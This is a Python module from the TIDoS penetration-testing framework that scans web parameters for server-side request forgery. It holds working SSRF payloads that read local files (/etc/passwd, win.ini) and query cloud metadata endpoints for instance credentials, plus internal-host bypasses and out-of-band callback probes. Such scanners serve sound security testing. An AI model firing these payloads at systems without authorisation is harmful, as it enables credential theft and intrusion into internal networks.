#!/usr/bin/env python3
# -*- coding: utf-8 -*-
#
#-:-:-:-:-:-:-:-:-:-:-:-:#
#    TIDoS Framework     #
#-:-:-:-:-:-:-:-:-:-:-:-:#

# This module requires TIDoS Framework
# https://github.com/0xInfection/TIDoS-Framework

"""Server-side request forgery scanner (response-based, with optional out-of-band)."""

from __future__ import annotations

import re

from core.methods import inject
from core.methods import modkit as kit
from core.methods import webinj
from core.methods.print import pvln

info = ("Tests every parameter (PARAM, or the ones found by crawling) for server-side request "
        "forgery. It makes the server fetch attacker-chosen targets and looks for proof it did: "
        "local file reads (file:///etc/passwd), cloud metadata (169.254.169.254), and internal "
        "hosts (127.0.0.1, ::1, 0.0.0.0, decimal-IP bypasses) whose response differs from an "
        "unreachable external control. Set OOB to a callback host for blind SSRF -- those probes "
        "are sent but can only be confirmed on your own listener.")
searchinfo = "Server-Side Request Forgery"
properties = {
    **inject.OPTIONS,
    **webinj.COOKIE_OPTION,
    "OOB": ["Out-of-band callback host for blind SSRF (e.g. abc.oast.pro); probes are sent, not verified", ""],
}

# (label, payloads to try, regex proving the fetch happened)
EVIDENCE = [
    ("local file read (/etc/passwd)",
     ["file:///etc/passwd", "file:/etc/passwd"],
     r"root:.*?:0:0:"),
    ("local file read (Windows)",
     ["file:///c:/windows/win.ini"],
     r"\[fonts\]|\[extensions\]|for 16-bit app support"),
    ("cloud metadata service (IMDS)",
     ["http://169.254.169.254/latest/meta-data/",
      "http://metadata.google.internal/computeMetadata/v1/",
      "http://[fd00:ec2::254]/latest/meta-data/"],
     # response-content tokens only -- never substrings of the request URL,
     # so a reflected payload cannot masquerade as a fetched metadata document
     r"ami-id|instance-id|ami-launch-index|instance-identity|InstanceProfileArn|"
     r"security-credentials/\w"),
]
COMPILED = [(label, payloads, re.compile(rx, re.I)) for label, payloads, rx in EVIDENCE]

# internal hosts whose response, when different from an external unreachable
# control, strongly suggests the server reached them (best-effort, "likely")
INTERNAL = ["http://127.0.0.1/", "http://localhost/", "http://[::1]/",
            "http://0.0.0.0/", "http://2130706433/"]
EXTERNAL_CONTROL = "http://tidos-ssrf-{}.invalid/"


def make_check(session, oob: str = ""):
    def check(point):
        base = inject.text(point.send(session, point.original))

        # 1) definitive evidence: the server returned file / metadata content
        for label, payloads, rx in COMPILED:
            for payload in payloads:
                body = inject.text(point.send(session, payload))
                m = rx.search(body or "")
                # the evidence must be fetched content, not the reflected payload URL
                if m and not rx.search(base or "") and m.group(0).lower() not in payload.lower():
                    return [inject.Finding(
                        point, payload, kind="SSRF (confirmed)",
                        evidence=f"{label}: the server fetched it and returned {m.group(0)[:60]!r}")]

        # 2) blind: fire an out-of-band probe (cannot be verified from here)
        if oob:
            point.send(session, f"http://{inject.marker()}.{oob.strip().lstrip('.')}/")

        # 3) best-effort differential: an internal host answers unlike an
        #    unreachable external one, and the payload is not merely reflected
        control = inject.text(point.send(session, EXTERNAL_CONTROL.format(inject.marker())))
        for payload in INTERNAL:
            body = inject.text(point.send(session, payload))
            if (body and payload not in body
                    and inject.ratio(body, control) < 0.6
                    and inject.ratio(body, base) < 0.95):
                return [inject.Finding(
                    point, payload, kind="SSRF (likely)",
                    evidence=f"internal target {payload} answered unlike an unreachable external host "
                             f"(confirm manually or via OOB)")]
        return []
    return check


def ssrf(target):
    pvln("request forgery")
    points = inject.discover(target, properties)
    if not points:
        return
    oob = kit.option(properties, "OOB", "Out-of-band callback host (blank to skip)", "")
    if oob:
        kit.info(f"Out-of-band probes will be sent to *.{oob.strip().lstrip('.')} -- "
                 "watch your listener; blind SSRF cannot be confirmed from here.")
    session = webinj.session(properties)
    findings = inject.scan(points, make_check(session, oob))
    inject.report(findings, kit.Recorder(target, kit.CRITICAL, "ssrf"),
                  clean="No server-side request forgery found.")


def attack(target):
    ssrf(target)
